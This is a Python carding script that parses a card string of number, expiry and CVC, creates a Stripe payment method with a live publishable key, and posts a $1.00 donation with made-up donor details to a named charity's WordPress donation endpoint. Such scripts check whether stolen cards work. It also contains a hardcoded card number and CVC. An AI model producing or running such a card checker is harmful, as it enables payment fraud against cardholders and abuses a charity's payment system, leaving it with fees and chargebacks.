import requests,re
import random
def Tele(ccx):
	ccx=ccx.strip()
	n = ccx.split("|")[0]
	mm = ccx.split("|")[1]
	yy = ccx.split("|")[2]
	cvc = ccx.split("|")[3]
	if "20" in yy:#Mo3gza
		yy = yy.split("20")[1]
	r = requests.session()
	
	random_amount1 = random.randint(1, 4)
	random_amount2 = random.randint(1, 99)

	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-site',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
	}
	
	data = 'type=card&card[number]=4632252044172315&card[cvc]=880&card[exp_month]=04&card[exp_year]=28&guid=NA&muid=NA&sid=NA&payment_user_agent=stripe.js%2F83a1f53796%3B+stripe-js-v3%2F83a1f53796%3B+card-element&key=pk_live_51JoYhXKLLoI4Kx09D6VgMRaIJWiq7tOneYXidRY3NlX9JIomtwZI0RQT4CaJ9cPWmtVNBqI1vYalwFczM8K14uje003XFZuNkn'
	
	response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
	
	pm = response.json()['id']
	
	headers = {
	    'authority': 'peersnet.org',
	    'accept': 'application/json, text/javascript, */*; q=0.01',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
	    'origin': 'https://peersnet.org',
	    'referer': 'https://peersnet.org/donate/',
	    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-origin',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
	    'x-requested-with': 'XMLHttpRequest',
	}
	
	data = {
	    'charitable_form_id': '696ce9fbc60d9',
	    '696ce9fbc60d9': '',
	    '_charitable_donation_nonce': 'a55317a8f5',
	    '_wp_http_referer': '/donate/',
	    'campaign_id': '7435',
	    'description': 'PEERS 2025 Year End Campaign',
	    'ID': '0',
	    'donation_amount': 'custom',
	    'custom_donation_amount': '1.00',
	    'recurring_donation': 'once',
	    'first_name': 'U Mann',
	    'last_name': 'Thu',
	    'email': 'elsapremium100@oemails.com',
	    'address': '27 Allen Street ',
	    'address_2': '',
	    'city': 'New York',
	    'state': 'New York ',
	    'postcode': '10002',
	    'country': 'US',
	    'phone': '+13035550123',
	    'dedication_acknowledgment': '',
	    'employer_match_company': '',
	    'gateway': 'stripe',
	    'stripe_payment_method': f'{pm}',
	    'action': 'make_donation',
	    'form_action': 'make_donation',
	}
	
	response = requests.post('https://peersnet.org/wp-admin/admin-ajax.php', headers=headers, data=data)
	
	return response.text